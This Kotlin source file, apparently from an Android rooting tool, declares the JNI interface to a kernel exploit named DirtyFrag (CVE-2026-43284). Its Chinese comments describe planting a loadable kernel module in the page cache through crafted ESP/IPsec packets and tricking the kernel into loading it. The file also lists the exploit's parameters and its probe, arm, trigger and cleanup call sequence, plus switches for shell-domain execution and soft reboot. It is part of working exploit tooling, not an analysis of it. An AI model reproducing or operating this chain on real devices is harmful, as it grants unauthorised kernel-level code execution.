package com.senseisu.ssu.jb

/**
 * DirtyFrag（CVE-2026-43284）的 JNI 接口。
 *
 * 这条链和 99491 / 98260 的形态完全不同：它不是「跑一个可执行文件」，
 * 而是把 LKM 通过 XFRM/ESP（IPsec）加密路径写到 page cache，再诱导内核加载。
 * 因为 CVE 本身就在 ESP 处理路径上，所以载荷必须自己造 ESP 报文。
 *
 * 参数含义：
 *   kmi         目标内核 KMI（如 android15-6.6），决定用哪个 LKM
 *   ko          LKM 字节
 *   spi         ESP 的 Security Parameter Index
 *   encapPort   ESP 封装端口
 *   senderPort  发包端口
 *   aes/hmac    加密与认证密钥
 *   ksudPath    配套 ksud 路径（可为 memfd 路径）
 *
 * 调用顺序：pinProbe → kmi → arm → trigger →（轮询 progress）→ finish
 */
object DfrNative {

    init {
        System.loadLibrary("gsdfr_app")
    }

    /** 探测目标环境是否具备利用条件，返回文本摘要 */
    external fun pinProbe(dir: String?): String

    /** 当前内核 KMI，如 android15-6.6 */
    external fun kmi(): String

    /** 把 ksud 放进 memfd，返回 /proc/<pid>/fd/<n> 路径；失败返回空串 */
    external fun ksudStageMemfd(data: ByteArray?): String

    /** 装填载荷。返回文本摘要 */
    external fun arm(
        kmi: String?,
        ko: ByteArray?,
        spi: Int,
        encapPort: Int,
        senderPort: Int,
        aes: ByteArray?,
        hmac: ByteArray?,
        ksudPath: String?,
    ): String

    /** 触发投放 */
    external fun trigger(): String

    /** 查询进度；op 由宿主导入端约定 */
    external fun progress(op: Int): String

    /** 收尾。force=true 时强制清理 */
    external fun finish(force: Boolean): String

    /** 是否允许 shell 域执行（部分机型需要 root 域） */
    external fun setAllowShell(on: Boolean)

    /** 结束后是否自动软重启 */
    external fun setSoftReboot(on: Boolean)

    /** 库是否可用（架构不匹配或加载失败时为 false） */
    fun available(): Boolean = runCatching {
        System.loadLibrary("gsdfr_app")
        true
    }.getOrDefault(false)
}
